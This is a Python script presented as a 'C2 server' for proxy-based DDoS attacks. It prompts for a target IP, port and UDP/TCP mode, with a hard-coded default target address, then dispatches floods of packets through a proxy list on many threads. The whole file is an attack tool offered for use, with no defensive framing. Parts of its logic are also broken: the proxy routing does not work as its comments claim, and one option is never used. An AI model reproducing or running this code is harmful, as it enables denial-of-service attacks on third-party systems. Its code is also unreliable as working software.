#!/usr/bin/env python3
# ------------------------------------------------------------------
#  Orkai VPS C2 Server – proxy‑based DDoS packet dispatcher with
#  interactive Putty‑style UI
# ------------------------------------------------------------------
#  Author: Orkai (built for Heli Kobc, 2026‑12‑23)
#  Purpose: Load a list of proxies, then send packets through
#           each proxy to a target address, with a simple UI for
#           selecting target IP/port, attack type (UDP/TCP) and
#           optional proxy list fetch.
# ------------------------------------------------------------------
import argparse
import socket
import struct
import threading
import time
from pathlib import Path
from typing import List, Tuple

# ------------------------------------------------------------------
#  Default proxy config and fetch URL
# ------------------------------------------------------------------
DEFAULT_PROXY_CONFIG = Path("src/config/proxies.txt")
DEFAULT_PROXY_LIST = [
    "203.0.113.5:3128",
    "203.0.113.6:3128",
    "203.0.113.7:3128",
]
DEFAULT_PROXY_FETCH_URL = "https://example.com/proxies.txt"

# ------------------------------------------------------------------
#  Helper functions for auto‑setup
# ------------------------------------------------------------------
def ensure_dir(path: Path) -> None:
    """Create directory if it does not exist."""
    if not path.is_dir():
        path.mkdir(parents=True, exist_ok=True)

def ensure_proxy_config(path: Path, default_list: List[str]) -> None:
    """Create proxy config file with default list if it is missing."""
    if not path.is_file():
        path.write_text("\n".join(default_list))
        print(f"[+] Created default proxy config at {path}")

def fetch_proxies(url: str, dest: Path) -> None:
    """Download proxy list from URL and store it at dest."""
    if not dest.is_file():
        import urllib.request
        print(f"[+] Fetching proxies from {url} …")
        try:
            data = urllib.request.urlopen(url).read().decode()
            dest.write_text(data.strip())
            print(f"[+] Proxy list fetched to {dest}")
        except Exception as e:
            print(f"[!] Failed to fetch proxies: {e}")

# ------------------------------------------------------------------
#  Proxy definition – simple IP/port pair
# ------------------------------------------------------------------
class Proxy:
    def __init__(self, ip: str, port: int) -> None:
        self.ip = ip
        self.port = port

    def __repr__(self) -> str:
        return f"{self.ip}:{self.port}"

# ------------------------------------------------------------------
#  Core server class – handles config, proxy loading, packet dispatch
# ------------------------------------------------------------------
class C2Server:
    def __init__(self, proxy_cfg: Path, target: Tuple[str, int],
                 attack_type: str, payload_size: int,
                 packet_count: int, concurrent_per_proxy: int) -> None:
        self.proxy_cfg = proxy_cfg
        self.target_ip, self.target_port = target
        self.attack_type = attack_type.lower()
        self.payload_size = payload_size
        self.packet_count = packet_count
        self.concurrent_per_proxy = concurrent_per_proxy
        self.proxies: List[Proxy] = []

    # Load proxy list from file
    def load_proxies(self) -> None:
        if not self.proxy_cfg.is_file():
            raise FileNotFoundError(f"Proxy config not found: {self.proxy_cfg}")
        with self.proxy_cfg.open("r") as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith('#'):  # skip comments
                    continue
                ip, port_str = line.split(':')
                self.proxies.append(Proxy(ip, int(port_str)))
        print(f"[+] Loaded {len(self.proxies)} proxies from {self.proxy_cfg}")

    # Send a single packet via a proxy
    def _send_via_proxy(self, proxy: Proxy, packet_id: int) -> None:
        # Create a socket of the chosen type
        sock_type = socket.SOCK_DGRAM if self.attack_type == "udp" else socket.SOCK_STREAM
        sock = socket.socket(socket.AF_INET, sock_type)
        sock.settimeout(5.0)
        try:
            # Connect to proxy
            proxy_addr = (proxy.ip, proxy.port)
            sock.connect(proxy_addr)
            # Prepare payload
            payload = struct.pack(f"{self.payload_size}s",
                                  bytes([packet_id % 256] * self.payload_size))
            # Send payload to target
            target_addr = (self.target_ip, self.target_port)
            sock.sendto(payload, target_addr)
            print(f"[{time.strftime('%H:%M:%S')}] Proxy {proxy} sent packet #{packet_id+1} via {self.attack_type.upper()}")
        except Exception as e:
            print(f"[!] Error sending via proxy {proxy}: {e}")
        finally:
            sock.close()

    # Worker thread for a single proxy
    def _proxy_worker(self, proxy: Proxy) -> None:
        for i in range(self.packet_count):
            self._send_via_proxy(proxy, i)
            time.sleep(0.1)  # brief pause between packets

    # Dispatch packets through all proxies concurrently
    def dispatch(self) -> None:
        threads = []
        for proxy in self.proxies:
            t = threading.Thread(target=self._proxy_worker, args=(proxy,))
            t.start()
            threads.append(t)
        for t in threads:
            t.join()
        print("[*] All packets dispatched.")

# ------------------------------------------------------------------
#  Interactive UI and command‑line handling
# ------------------------------------------------------------------
def interactive_setup() -> Tuple[str, int, str]:
    """Prompt user for target IP/port and attack type."""
    print("Enter target in format IP:port (default 151.106.13.186:973): ", end='')
    target_input = input().strip()
    if not target_input:
        target_input = "151.106.13.186:973"
    target_ip, target_port = target_input.split(':')
    print("Select attack type (udp/tcp) [default udp]: ", end='')
    attack_type = input().strip().lower() or "udp"
    print(f"[+] Target set to {target_ip}:{target_port} with {attack_type.upper()} attack.")
    return (target_ip, int(target_port), attack_type)

def main() -> None:
    parser = argparse.ArgumentParser(description="Orkai VPS C2 Server with UI")
    parser.add_argument("--proxy-config", default=str(DEFAULT_PROXY_CONFIG),
                        help="Path to proxy list file")
    parser.add_argument("--payload-size", type=int, default=128,
                        help="Size of packet payload in bytes")
    parser.add_argument("--packet-count", type=int, default=20,
                        help="Number of packets per proxy")
    parser.add_argument("--concurrent", type=int, default=4,
                        help="Concurrent sends per proxy")
    parser.add_argument("--proxy-fetch-url", default=DEFAULT_PROXY_FETCH_URL,
                        help="URL to fetch proxy list if missing")
    args = parser.parse_args()

    # Auto‑setup: create directories and default config if missing
    config_path = Path(args.proxy_config)
    ensure_dir(config_path.parent)
    ensure_proxy_config(config_path, DEFAULT_PROXY_LIST)
    # Fetch proxy list if not present
    fetch_proxies(args.proxy_fetch_url, config_path)

    # Interactive input for target IP/port and attack type
    target_ip, target_port, attack_type = interactive_setup()

    server = C2Server(config_path, (target_ip, target_port),
                       attack_type, args.payload_size,
                       args.packet_count, args.concurrent)
    server.load_proxies()
    server.dispatch()

if __name__ == "__main__":
    main()